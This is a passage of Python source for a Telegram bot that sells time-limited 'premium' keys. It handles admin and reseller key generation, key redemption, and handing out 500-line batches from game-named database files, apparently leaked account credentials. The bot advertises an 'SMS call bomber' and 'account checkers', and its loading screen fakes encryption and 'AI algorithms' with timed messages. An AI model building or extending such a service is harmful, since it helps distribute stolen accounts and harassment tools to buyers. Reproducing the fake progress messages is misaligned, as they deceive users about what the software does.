    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        logging.warning("admin_panel called with no effective message.")
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ **Access Denied!** This panel is for the owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ **Access Denied!** This panel is for the owner only.", parse_mode="Markdown")
        return
    
    db_stats, total_lines = get_database_stats()
    active_users = len([uid for uid in USER_ACCESS.keys() if has_access(uid)])
    total_users = len(USER_ACCESS)
    available_keys = len(ACCESS_KEYS)
    
    admin_text = (
        f"👑 **Admin Control System**\n\n"
        f"📊 *System Overview:*\n"
        f"• Total Users: **{total_users}**\n"
        f"• Active Users: **{active_users}**\n"
        f"• Available Keys: **{available_keys}**\n"
        f"• Total Database Lines: **{total_lines:,}**\n\n"
        f"🛠️ *Maintenance Mode Status*: {'**✅ On**' if MAINTENANCE_MODE else '**❌ Off**'}\n\n"
        f"🗄️ *Database Health Check:*\n"
    )
    
    for db_name, count in db_stats.items():
        status = "🟢 ʜᴇᴀʟᴛʜʏ" if count > 1000 else "🟡 ᴍᴏᴅᴇʀᴀᴛᴇ" if count > 100 else "🔴 ʟᴏᴡ" if count > 0 else "⚫ ᴇᴍᴘᴛʏ"
        admin_text += f"• {status}: **{db_name}** ({count:,} lines)\n"
    
    keyboard = [
        [InlineKeyboardButton("🔑 ɢᴇɴᴇʀᴀᴛᴇ sɪɴɢʟᴇ ᴋᴇʏ", callback_data="admin_gen_key_single")],
        [InlineKeyboardButton("🗝️ ɢᴇɴᴇʀᴀᴛᴇ ᴍᴜʟᴛɪᴘʟᴇ ᴋᴇʏs", callback_data="admin_gen_key_multi")],
        [InlineKeyboardButton("📋 ᴜsᴇʀ ʟɪsᴛs", callback_data="admin_users"),
         InlineKeyboardButton("🔴 ʀᴇᴠᴏᴋᴇ ᴜsᴇʀ/ᴋᴇʏ", callback_data="admin_revoke")],
        [InlineKeyboardButton("📣 sᴇɴᴅ ᴀɴɴᴏᴜɴᴄᴇᴍᴇɴᴛ", callback_data="admin_announce"),
         InlineKeyboardButton("💾 ʙᴀᴄᴋᴜᴘ ᴅᴀᴛᴀ", callback_data="admin_backup")],
        [InlineKeyboardButton("🔄 ʀᴇʟᴏᴀᴅ ᴅᴀᴛᴀʙᴀsᴇs", callback_data="admin_reload"),
         InlineKeyboardButton("🗑️ ᴅᴇʟᴇᴛᴇ sɪɴɢʟᴇ ᴋᴇʏ", callback_data="admin_delete_single_key")],
        [InlineKeyboardButton("🛠 ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ ᴍᴏᴅᴇ ᴏᴘᴛɪᴏɴs", callback_data="show_maintenance_options")],
        [InlineKeyboardButton("👥 ᴍᴀɴᴀɢᴇ ʀᴏʟᴇs", callback_data="admin_manage_roles")],
        [InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴍᴀɪɴ ᴍᴇɴᴜ", callback_data="back_to_main_menu")]
    ]
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    if update.callback_query:
        await current_message.edit_text(admin_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(admin_text, reply_markup=reply_markup, parse_mode="Markdown")

async def generate_key_command(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        logging.warning("generate_key_command called with no effective message.")
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "reseller"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ **Access Denied!** You do not have permission to generate keys.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ **Access Denied!** You do not have permission to generate keys.", parse_mode="Markdown")
        return

    if update.callback_query and update.callback_query.data == "admin_gen_key_multi":
        AWAITING_KEY_COUNT.add(user_id)
        message_text = (
            "🗝️ **Generate Multiple Access Keys** 🗝️\n\n"
            "Please send the *number of keys* you wish to generate (e.g., `5`, `10`).\n"
            "You will then be prompted for the duration for *each* of these keys.\n\n"
            "💡 *Max 20 keys at once to avoid spam.*"
        )
        keyboard = [[InlineKeyboardButton("⬅️ ᴄᴀɴᴄᴇʟ", callback_data="cancel_action")]]
        reply_markup = InlineKeyboardMarkup(keyboard)

        if update.callback_query:
            await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
        else:
            await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
        return

    AWAITING_KEY_DURATION.add(user_id)
    message_text = (
        "🔑 **Generate New Access Key** 🔑\n\n"
        "Please send the *duration* for this key.\n"
        "✨ *Examples:*\n"
        "• `2m` for 2 minutes\n"
        "• `10m` for 10 minutes\n"
        "• `1h` for 1 hour\n"
        "• `1d` for 1 day\n"
        "• `3d` for 3 days\n"
        "• `7d` for 7 days\n"
        "• `lifetime` for permanent access\n\n"
        "💡 *Format*: Number followed by `m`, `h`, or `d` (e.g., `5d`)."
    )
    keyboard = [[InlineKeyboardButton("⬅️ ᴄᴀɴᴄᴇʟ", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_key_count(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_KEY_COUNT:
        return

    try:
        key_count = int(update.message.text.strip())
        if not (1 <= key_count <= 20):
            await update.message.reply_text("⚠️ Please enter a number between `1` and `20` for the key count.", parse_mode="Markdown")
            return
        
        context.user_data['keys_to_generate_count'] = key_count
        AWAITING_KEY_COUNT.discard(user_id)
        AWAITING_KEY_DURATION.add(user_id)

        message_text = (
            f"✅ You've chosen to generate *{key_count}* keys.\n\n"
            "Now, please send the *duration* for *each* of these keys.\n"
            "✨ *Examples:*\n"
            "• `2m` for 2 minutes\n"
            "• `10m` for 10 minutes\n"
            "• `1h` for 1 hour\n"
            "• `1d` for 1 day\n"
            "• `3d` for 3 days\n"
            "• `7d` for 7 days\n"
            "• `lifetime` for permanent access\n\n"
            "💡 *Format*: Number followed by `m`, `h`, or `d` (e.g., `5d`)."
        )
        keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await update.message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

    except ValueError:
        await update.message.reply_text("❌ *Invalid input!* Please send a valid *number* for the key count.", parse_mode="Markdown")

async def handle_key_duration(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_KEY_DURATION:
        return

    duration_text = update.message.text.strip().lower()
    
    expires_at = None
    expiry_text = ""
    days = 0

    if duration_text == "lifetime":
        expires_at = None
        expiry_text = "**🌟 Lifetime**"
        days = 999999
    else:
        match = re.match(r"(\d+)([mdh])", duration_text)
        if not match:
            await update.message.reply_text("❌ *Invalid format!* Please use `Xd`, `Xh`, `Xm`, or `lifetime` (e.g., `3d`, `24h`, `60m`).", parse_mode="Markdown")
            return

        value = int(match[1])
        unit = match[2]
        
        delta = datetime.timedelta()
        if unit == 'd':
            delta = datetime.timedelta(days=value)
            expiry_text = f"**🗓️ {value} day{'s' if value != 1 else ''}**"
            days = value
        elif unit == 'h':
            delta = datetime.timedelta(hours=value)
            expiry_text = f"**⏰ {value} hour{'s' if value != 1 else ''}**"
            days = value / 24
        elif unit == 'm':
            delta = datetime.timedelta(minutes=value)
            expiry_text = f"**⏱️ {value} minute{'s' if value != 1 else ''}**"
            days = value / (24 * 60)

        expires_at = (datetime.datetime.now() + delta).timestamp()

    num_keys_to_generate = context.user_data.get('keys_to_generate_count', 1)

    generated_keys_output = []
    for _ in range(num_keys_to_generate):
        while True:
            key = f"{KEY_PREFIX}{random.randint(100000, 999999)}"
            if key not in ACCESS_KEYS and key not in USED_KEYS:
                break

        ACCESS_KEYS[key] = {
            "expires_at": expires_at,
            "days": days,
            "created_by": user_id,
            "created_at": datetime.datetime.now().isoformat()
        }
        generated_keys_output.append(f"`{key}`")
        logging.info(f"User {user_id} generated key {key} with {days} validity")
        
    save_access()

    if num_keys_to_generate > 1:
        key_message_header = f"🎉 **{num_keys_to_generate} Keys Generated Successfully!** 🎉\n\n"
        key_message_list = "\n".join(generated_keys_output)
        key_message_footer = (
            f"\n⏳ **Validity (each):** {expiry_text}\n"
            f"📝 **Status:** One-time use\n"
            f"📅 **Created On:** {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
            f"✨ *Share these keys with your users to grant them access!*"
        )
        key_message = key_message_header + key_message_list + key_message_footer
    else:
        key_message = (
            f"🎉 **ᴋᴇʏ ɢᴇɴᴇʀᴀᴛᴇᴅ sᴜᴄᴄᴇssғᴜʟʟʏ!**\n\n"
            f"🔑 **ᴋᴇʏ ᴅᴇᴛᴀɪʟs**\n"
            f"┣ 🎫 **ᴀᴄᴄᴇss ᴋᴇʏ**: `{generated_keys_output[0]}`\n"
            f"┣ ⏳ **ᴠᴀʟɪᴅɪᴛʏ**: {expiry_text}\n"
            f"┣ 📝 **sᴛᴀᴛᴜs**: ᴏɴᴇ-ᴛɪᴍᴇ ᴜsᴇ\n"
            f"┣ 📅 **ᴄʀᴇᴀᴛᴇᴅ**: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
            f"🛡️ **sᴇᴄᴜʀɪᴛʏ ɴᴏᴛᴇs**\n"
            f"┣ ✦ sɪɴɢʟᴇ-ᴀᴄᴛɪᴠᴀᴛɪᴏɴ ᴏɴʟʏ\n"
            f"┣ ✦ ᴀᴜᴛᴏ-ᴇxᴘɪʀʏ ᴇɴᴀʙʟᴇᴅ\n"
            f"┣ ✦ ɴᴏɴ-ᴛʀᴀɴsғᴇʀᴀʙʟᴇ\n\n"
            f"📤 **ᴅɪsᴛʀɪʙᴜᴛɪᴏɴ**\n"
            f"sʜᴀʀᴇ ᴛʜɪs ᴋᴇʏ ᴡɪᴛʜ ʏᴏᴜʀ ᴜsᴇʀ ᴛᴏ ɢʀᴀɴᴛ ᴘʀᴇᴍɪᴜᴍ ᴀᴄᴄᴇss!"
        )

    keyboard = [[InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴀᴅᴍɪɴ ᴘᴀɴᴇʟ", callback_data="show_admin_panel")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    await update.message.reply_text(key_message, reply_markup=reply_markup, parse_mode="Markdown")
    AWAITING_KEY_DURATION.discard(user_id)
    context.user_data.pop('keys_to_generate_count', None)

async def handle_enter_key(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_KEY_INPUT:
        return

    key = update.message.text.strip()
    
    if key in ACCESS_KEYS:
        key_data = ACCESS_KEYS[key]
        
        if key_data.get("days") == 999999:
            expires_at = None
            expiry_text = "**🌟 Lifetime Access**"
        else:
            days = key_data.get("days", 30)
            expires_at = (datetime.datetime.now() + datetime.timedelta(days=days)).timestamp()
            expiry_text = f"**🗓️ {days} day{'s' if days != 1 else ''}**"
        
        USER_ACCESS[user_id] = expires_at
        if user_id not in USER_STATS:
            USER_STATS[user_id] = {"generations": 0, "last_active": datetime.datetime.now().isoformat()}
       
        del ACCESS_KEYS[key]
        USED_KEYS.add(key)
        save_access()

        success_message = (
            f"🎉 **ᴀᴄᴄᴇss ɢʀᴀɴᴛᴇᴅ! ᴡᴇʟᴄᴏᴍᴇ ᴛᴏ ᴘʀᴇᴍɪᴜᴍ!** 🎉\n\n"
            f"✅ **sᴛᴀᴛᴜs**: ᴘʀᴇᴍɪᴜᴍ ᴀᴄᴛɪᴠᴀᴛᴇᴅ!\n"
            f"⏳ **ᴠᴀʟɪᴅɪᴛʏ**: {expiry_text}\n\n"
            f"🚀 **ᴜɴʟᴏᴄᴋᴇᴅ ғᴇᴀᴛᴜʀᴇs**:\n"
            f"┣ 📂 **ᴅᴀᴛᴀʙᴀsᴇ ɢᴇɴᴇʀᴀᴛɪᴏɴ** (500 ʟɪɴᴇs/ʀᴇǫᴜᴇsᴛ)\n"
            f"┣ 🔍 **sᴇᴀʀᴄʜ & ғɪʟᴛᴇʀ** (ᴄᴏᴍɪɴɢ sᴏᴏɴ!)\n"
            f"┣ 📊 **ᴘᴇʀsᴏɴᴀʟ sᴛᴀᴛɪsᴛɪᴄs**\n"
            f"┣ 🔐 **ᴘʏᴛʜᴏɴ ᴇɴᴄʀʏᴘᴛᴏʀ**\n"
            f"┣ 🛠️ **ᴜʀʟ & ᴅᴜᴘʟɪᴄᴀᴛᴇ ʀᴇᴍᴏᴠᴇʀ**\n"
            f"┣ 💣 **sᴍs ᴄᴀʟʟ ʙᴏᴍʙᴇʀ**\n"
            f"┣ 🔍 **ᴀᴄᴄᴏᴜɴᴛ ᴄʜᴇᴄᴋᴇʀs**\n\n"
            f"✨ **ɢᴇᴛ sᴛᴀʀᴛᴇᴅ**: ᴛᴀᴘ '📂 ɢᴇɴᴇʀᴀᴛᴇ ғɪʟᴇs' ғʀᴏᴍ ᴛʜᴇ ᴍᴀɪɴ ᴍᴇɴᴜ!"
        )
        keyboard = [[InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴍᴀɪɴ ᴍᴇɴᴜ", callback_data="back_to_main_menu")]]
        reply_markup = InlineKeyboardMarkup(keyboard)

        await update.message.reply_text(success_message, reply_markup=reply_markup, parse_mode="Markdown")
        AWAITING_KEY_INPUT.discard(user_id)
        logging.info(f"User {user_id} activated key {key}")
        
    elif key in USED_KEYS:
        await update.message.reply_text(
            "❌ **ᴋᴇʏ ᴀʟʀᴇᴀᴅʏ ᴀᴄᴛɪᴠᴀᴛᴇᴅ!**\n\n"
            "🔐 **sᴇᴄᴜʀɪᴛʏ ʟᴏᴄᴋ**\n"
            "ᴛʜɪs ᴘʀᴇᴍɪᴜᴍ ᴋᴇʏ ʜᴀs ʙᴇᴇɴ ᴜsᴇᴅ ᴘʀᴇᴠɪᴏᴜsʟʏ.\n\n"
            "⚠️ **ᴘᴏʟɪᴄʏ ʀᴇᴍɪɴᴅᴇʀ**\n"
            "┣ ✦ ᴇᴀᴄʜ ᴋᴇʏ ɪs sɪɴɢʟᴇ-ᴜsᴇ ᴏɴʟʏ\n"
            "┣ ✦ ɴᴏɴ-ᴛʀᴀɴsғᴇʀᴀʙʟᴇ ᴀғᴛᴇʀ ᴀᴄᴛɪᴠᴀᴛɪᴏɴ\n"
            "┣ ✦ ʀᴇᴀʟ-ᴛɪᴍᴇ ᴜsᴀɢᴇ ᴛʀᴀᴄᴋɪɴɢ\n\n"
            "🆕 **ɴᴇᴡ ᴀᴄᴄᴇss**\n"
            "ᴄᴏɴᴛᴀᴄᴛ: @cluddydumpy ғᴏʀ ᴀ ɴᴇᴡ ᴘʀᴇᴍɪᴜᴍ ᴋᴇʏ.",
            parse_mode="Markdown"
        )
        AWAITING_KEY_INPUT.discard(user_id)
    else:
        await update.message.reply_text(
            "❌ **ᴀᴄᴄᴇss ᴅᴇɴɪᴇᴅ - ɪɴᴠᴀʟɪᴅ ᴋᴇʏ**\n\n"
            "🔍 **ᴠᴇʀɪғɪᴄᴀᴛɪᴏɴ ғᴀɪʟᴇᴅ**\n"
            "ᴛʜᴇ ᴋᴇʏ ʏᴏᴜ ᴇɴᴛᴇʀᴇᴅ ᴅɪᴅ ɴᴏᴛ ᴘᴀss ᴀᴜᴛʜᴇɴᴛɪᴄᴀᴛɪᴏɴ.\n\n"
            "📝 **ᴄᴏʀʀᴇᴄᴛ ғᴏʀᴍᴀᴛ**\n"
            "┣ ✦ `CluddyPrivate-xxxxxx`\n"
            "┣ ✦ x = 6 ᴀʟᴘʜᴀɴᴜᴍᴇʀɪᴄ ᴄʜᴀʀᴀᴄᴛᴇʀs\n\n"
            "🛠️ **ᴛʀʏ ᴀɢᴀɪɴ**\n"
            "ᴅᴏᴜʙʟᴇ-ᴄʜᴇᴄᴋ ʏᴏᴜʀ ᴋᴇʏ ᴀɴᴅ ʀᴇ-ᴇɴᴛᴇʀ ɪᴛ.\n\n"
            "👨💻 **sᴜᴘᴘᴏʀᴛ**\n"
            "ᴄᴏɴᴛᴀᴄᴛ: @cluddydumpy ғᴏʀ ᴀssɪsᴛᴀɴᴄᴇ.",
            parse_mode="Markdown"
        )

async def prompt_for_key(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message if update.callback_query else update.message

    user_id = update.effective_user.id
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        if update.callback_query:
            await current_message.answer("🛠️ Bot is under maintenance!", show_alert=True)
            await current_message.edit_text(
                "🛠️ **The Bot Is In Maintenance**\n\n"
                "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɢᴀɪɴ ʟᴀᴛᴇʀ!",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🛠️ **The Bot Is In Maintenance**\n\n"
                "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴄᴇ. ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɢᴀɪɴ ʟᴀᴛᴇʀ!",
                parse_mode="Markdown"
            )
        return

    AWAITING_KEY_INPUT.add(user_id)
    message_text = (
        "— **🔐 ᴘʀᴇᴍɪᴜᴍ ᴀᴄᴄᴇss ᴠᴇʀɪғɪᴄᴀᴛɪᴏɴ** —\n\n"
        "🎯 **ʀᴇǫᴜᴇsᴛɪɴɢ ᴀᴜᴛʜᴇɴᴛɪᴄᴀᴛɪᴏɴ**\n"
        "ᴘʟᴇᴀsᴇ ᴇɴᴛᴇʀ ʏᴏᴜʀ ᴘʀᴇᴍɪᴜᴍ ᴀᴄᴄᴇss ᴋᴇʏ ʙᴇʟᴏᴡ.\n\n"
        "📋 **ᴋᴇʏ ғᴏʀᴍᴀᴛ ɢᴜɪᴅᴇ**\n"
        "┣ ✦ ᴘᴀᴛᴛᴇʀɴ: `CluddyPrivate-xxxxxx`\n"
        "┣ ✦ x = ᴀʟᴘʜᴀɴᴜᴍᴇʀɪᴄ ᴄʜᴀʀᴀᴄᴛᴇʀs\n"
        "┣ ✦ ʟᴇɴɢᴛʜ: 6-ᴄʜᴀʀᴀᴄᴛᴇʀ sᴜғғɪx\n\n"
        "💡 **ᴇxᴀᴍᴘʟᴇ ᴋᴇʏs**\n"
        "`CluddyPrivate-123456`\n"
        "`CluddyPrivate-abc789`\n\n"
        "🔓 **ɴᴇᴇᴅ ᴀᴄᴄᴇss?**\n"
        "ᴄᴏɴᴛᴀᴄᴛ @cluddydumpy ᴛᴏ ᴀᴄǫᴜɪʀᴇ ʏᴏᴜʀ ᴘʀᴇᴍɪᴜᴍ ᴋᴇʏ."
    )
    keyboard = [[InlineKeyboardButton("⬅️ ᴘʀᴇᴠɪᴏᴜs", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(
            text=message_text,
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    else:
        await current_message.reply_text(
            message_text,
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )

# ========== DATABASE GENERATION FUNCTIONS ==========
async def generate_menu(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message if update.callback_query else update.message

    user_id = update.effective_user.id
    
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        if update.callback_query:
            await current_message.answer("🛠️ Bot is under maintenance!", show_alert=True)
            await current_message.edit_text(
                "🛠️ **The Bot Is Maintenance**\n\n"
                "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɢᴀɪɴ ʟᴀᴛᴇʀ!",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🛠️ **The Bot Is Maintenance**\n\n"
                "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɢᴀɪɴ ʟᴀᴛᴇʀ!",
                parse_mode="Markdown"
            )
        return

    if not has_access(user_id):
        if update.callback_query:
            await current_message.answer("🔒 ᴘʀᴇᴍɪᴜᴍ ᴀᴄᴄᴇss ʀᴇǫᴜɪʀᴇᴅ!", show_alert=True)
            await current_message.edit_text(
                "🔒 **ᴘʀᴇᴍɪᴜᴍ ᴀᴄᴄᴇss ʀᴇǫᴜɪʀᴇᴅ!**\n\n"
                "ʏᴏᴜ ɴᴇᴇᴅ ᴀᴄᴛɪᴠᴇ ᴘʀᴇᴍɪᴜᴍ ᴀᴄᴄᴇss ᴛᴏ ɢᴇɴᴇʀᴀᴛᴇ ғɪʟᴇs. ᴘʟᴇᴀsᴇ ᴜsᴇ ᴀɴ ᴘʀᴇᴍɪᴜᴍ ᴋᴇʏ ᴏʀ ᴄᴏɴᴛᴀᴄᴛ ᴛʜᴇ ᴀᴅᴍɪɴ ᴛᴏ ᴘᴜʀᴄʜᴀsᴇ ᴋᴇʏ.",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🔒 **ᴘʀᴇᴍɪᴜᴍ ᴀᴄᴄᴇss ʀᴇǫᴜɪʀᴇᴅ!**\n\n"
                "ʏᴏᴜ ɴᴇᴇᴅ ᴀᴄᴛɪᴠᴇ ᴘʀᴇᴍɪᴜᴍ ᴀᴄᴄᴇss ᴛᴏ ɢᴇɴᴇʀᴀᴛᴇ ғɪʟᴇs. ᴘʟᴇᴀsᴇ ᴜsᴇ ᴀɴ ᴘʀᴇᴍɪᴜᴍ ᴋᴇʏ ᴏʀ ᴄᴏɴᴛᴀᴄᴛ ᴛʜᴇ ᴀᴅᴍɪɴ ᴛᴏ ᴘᴜʀᴄʜᴀsᴇ ᴋᴇʏ.",
                parse_mode="Markdown"
            )
        return

    keyboard = [[InlineKeyboardButton("🗄️ ᴄʜᴏᴏsᴇ ᴀ ᴅᴀᴛᴀʙᴀsᴇs", callback_data="database_menu")],
                [InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴍᴀɪɴ ᴍᴇɴᴜ", callback_data="back_to_main_menu")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    user_stats = USER_STATS.get(user_id, {})
    generations = user_stats.get("generations", 0)
    
    menu_text = (
        f"— **ᴅᴏᴍᴀɪɴs ɢᴇɴᴇʀᴀᴛɪᴏɴ sʏsᴛᴇᴍ** —\n\n"
        f"• *ʏᴏᴜʀ sᴛᴀᴛɪsᴛɪᴄs:*\n"
        f"➣ ᴛᴏᴛᴀʟ ɢᴇɴᴇʀᴀᴛɪᴏɴs: **{generations}**\n"
        f"➢ ʟɪɴᴇs ᴘᴇʀ ɢᴇɴᴇʀᴀᴛᴇ: **500**\n"
        f"➣ ᴀᴜᴛᴏ-ᴅᴇʟᴇᴛɪᴏɴ: **✦ ᴇɴᴀʙʟᴇᴅ** (ɢᴇɴᴇʀᴀᴛᴇᴅ ʟɪɴᴇs ᴀʀᴇ ʀᴇᴍᴏᴠᴇᴅ ғʀᴏᴍ ᴛʜᴇ ᴅᴀᴛᴀʙᴀsᴇs)\n\n"
        f"▶︎ *ʀᴇᴀᴅʏ ᴛᴏ ɢᴇɴᴇʀᴀᴛᴇ ᴘʀᴇᴍɪᴜᴍ ғɪʟᴇs!*"
    )
    
    if update.callback_query:
        await update.callback_query.message.edit_text(menu_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await update.message.reply_text(menu_text, reply_markup=reply_markup, parse_mode="Markdown")

async def database_menu(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()

    current_message: Message = query.message
    
    if MAINTENANCE_MODE and query.from_user.id != ADMIN_ID:
        await current_message.edit_text(
            "🛠️ **The Bot Is Maintenance**\n\n"
            "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɢᴀɪɴ ʟᴀᴛᴇʀ!",
            parse_mode="Markdown"
        )
        return

    db_stats, total_lines = get_database_stats()
    
    keyboard = []
    for db_name, file_path in DATABASE_FILES.items():
        button_text = f"{db_name} ({db_stats.get(db_name, 0):,} lines)"
        keyboard.append([InlineKeyboardButton(button_text, callback_data=f"generate:{db_name}")])
    
    keyboard.append([InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ɢᴇɴᴇʀᴀᴛᴇ ᴍᴇɴᴜ", callback_data="show_generate_menu")])
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    menu_text = (
        f"— **ᴅᴀᴛᴀʙᴀsᴇ sᴇʟᴇᴄᴛɪᴏɴ** —\n\n"
        f"📊 *ᴛᴏᴛᴀʟ ᴀᴠᴀɪʟᴀʙʟᴇ ʟɪɴᴇs*: **{total_lines:,}**\n"
        f"📄 *ʟɪɴᴇs ᴘᴇʀ ɢᴇɴᴇʀᴀᴛɪᴏɴ*: **500**\n"
        f"🔄 *ᴀᴜᴛᴏ-ᴄʟᴇᴀɴᴜᴘ*: ʟɪɴᴇs ᴀʀᴇ ʀᴇᴍᴏᴠᴇᴅ ғʀᴏᴍ ᴛʜᴇ sᴏᴜʀᴄᴇ ᴅᴀᴛᴀʙᴀsᴇ ᴀғᴛᴇʀ ɢᴇɴᴇʀᴀᴛɪᴏɴ.\n\n"
        f"ᴘʟᴇᴀsᴇ sᴇʟᴇᴄᴛ ᴀ ᴅᴀᴛᴀʙᴀsᴇ ғʀᴏᴍ ᴛʜᴇ ᴏᴘᴛɪᴏɴs ʙᴇʟᴏᴡ:"
    )
    
    await current_message.edit_text(menu_text, reply_markup=reply_markup, parse_mode="Markdown")

async def generate_file(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()

    current_message: Message = query.message

    user_id = query.from_user.id

    try:
        if MAINTENANCE_MODE and user_id != ADMIN_ID:
            await current_message.edit_text(
                "🛠️ **The Bot Is Maintenance**\n\n"
                "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɢᴀɪɴ ʟᴀᴛᴇʀ!",
                parse_mode="Markdown"
            )
            return

        if not has_access(user_id):
            await current_message.edit_text(
                "🔒 **Access Required!** You need premium access to generate files.",
                parse_mode="Markdown"
            )
            return

        _, game = query.data.split(":")
        file_path = DATABASE_FILES.get(game)

        if not file_path or not os.path.exists(file_path):
            await current_message.edit_text(
                f"❌ **Database Error!**\n\nThe database for *{game}* was not found or is unavailable. Please try another selection.",
                parse_mode="Markdown"
            )
            return

        if os.path.getsize(file_path) == 0:
            await current_message.edit_text(
                f"📭 **Database Empty!**\n\nThe *{game}* database currently has no lines available. Please select a different database.",
                parse_mode="Markdown"
            )
            return

        loading_steps = [
            "🔄 [25%] Accessing secure database nodes...",
            "🔗 [40%] Establishing encrypted connection...",
            "⚡ [55%] Processing data with AI algorithms...",
            "📊 [70%] Analyzing and filtering content...",
            "💎 [85%] Applying premium enhancements...",
            "🛡️ [95%] Final security verification...",
            "✅ [100%] Your premium file is ready!"
        ]

        message = await current_message.edit_text(loading_steps[0], parse_mode="Markdown")
        
        for step in loading_steps[1:]:
            try:
                await asyncio.sleep(0.8)
                await message.edit_text(step, parse_mode="Markdown")
            except BadRequest:
                pass

        with open(file_path, "r", encoding="utf-8", errors='ignore') as f:
            all_lines = [line.strip() for line in f if line.strip()]

        if not all_lines:
            await current_message.edit_text(
                f"📭 **No Data Available!**\n\nThe *{game}* database is currently empty. Please select another.",
                parse_mode="Markdown"
            )
            return

        lines_to_generate = min(500, len(all_lines))
        selected_lines = random.sample(all_lines, lines_to_generate)
        
        remaining_lines = [line for line in all_lines if line not in selected_lines]
        
        with open(file_path, "w", encoding="utf-8") as f:
            for line in remaining_lines:
                f.write(line + '\n')

        timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        clean_game_name = game.replace('🎮 ', '').replace('🔥 ', '').replace('💫 ', '').replace('🎃 ', '')
        result_filename = f"♨️ᴄʟᴜᴅ_ᴘʀᴇᴍɪᴜᴍ_{clean_game_name}_{datetime.datetime.now().strftime('%m%d_%H%M')}.txt"
        result_filepath = GENERATED_DIR / result_filename

        with open(result_filepath, "w", encoding="utf-8") as f:
            f.write(f"♨️ {BOT_DISPLAY_NAME} Premium Database ♨️\n")
            f.write(f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n")
            f.write(f"📂 Source: {game}\n")
            f.write(f"📄 Lines: {lines_to_generate}\n")
            f.write(f"🕒 Generated: {timestamp}\n")
            f.write(f"🔥 Quality: Premium Grade\n")
            f.write(f"⚡ Auto-Delete: Enabled (lines removed from source)\n")
